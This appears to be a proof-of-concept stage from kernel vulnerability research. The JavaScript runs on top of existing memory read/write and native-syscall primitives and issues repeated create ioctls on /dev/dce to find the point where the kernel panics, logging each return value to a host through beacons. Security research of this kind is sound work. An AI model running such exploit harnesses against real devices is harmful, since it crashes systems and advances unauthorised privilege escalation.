// Finding 6 — W1a-diagnostic: live-EOP ceiling, driven from poc_main.
//
// The monolithic ROP version dies inside the pivot, so a panic leaves no trace of
// which create killed it. Here every create is its own native_syscall issued from
// poc_main, with a beacon+flush after it, so the host log keeps every prior return
// value and the create OUT fields (GPU VA @ arg+0x08, size @ arg+0x10).
//
// Question it answers: is the ceiling a count of live EOPs, or a VA-region
// boundary (last good VA + stride tells us which), and does create #N panic
// in-kernel or return an error? Known from the bisect: 17 live ok, 18 panics.
//
// Swap over payload.js. Restore anything with: cp <file> payload.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (= 2) comes from core.js — do NOT redeclare (shared global scope).
const DCE_IOCTL = 0xc0588212;
const DCE_F = 0x1000; // id = (F>>8)&0x3f = 0x10, gate test 0x3000 passes
const N_LIVE = 20; // run past the known 18-panic to see how it dies

let lp = null;

function lp_hex(off, bytes) {
  let s = '';
  for (let k = bytes - 1; k >= 0; k--) s += stage_view.getUint8(off + k).toString(16).padStart(2, '0');
  return s;
}

// No work in the chain: every syscall is issued from poc_main so each is preceded
// by a flushed beacon (a panic mid-sequence keeps the whole trail).
function poc_run() {
  return [];
}

function poc_main() {
  const backing = native_context.stage.backing;
  const arg = malloc(0x58);
  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);
  lp = { arg_off: arg - backing };
  beacon('LIVE', 'enter');
  flush_beacons();

  const fd = native_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  beacon('LIVE', `open=${fd}`);
  flush_beacons();
  if (fd < 0n) {
    beacon('LIVE', `open failed -> ${fd}`);
    flush_beacons();
    return;
  }

  for (let k = 0; k < N_LIVE; k++) {
    const id = 0x10 + k;
    for (let i = 0; i < 0x58; i += 8) write64(arg + i, 0);
    write32(arg + 0x00, 0); // op = create
    write32(arg + 0x04, (id << 8) | DCE_F & 0xff); // F low byte unused; id bits 8..13
    const ret = native_syscall(SYS_IOCTL, [fd, DCE_IOCTL, arg]);
    beacon(
      'LIVE',
      `k=${k} id=0x${id.toString(16)} ret=${ret} va=0x${lp_hex(lp.arg_off + 0x08, 8)} size=0x${lp_hex(lp.arg_off + 0x10, 8)}`,
    );
    flush_beacons();
  }
  beacon('LIVE', `survived ${N_LIVE} creates`);
  flush_beacons();
}
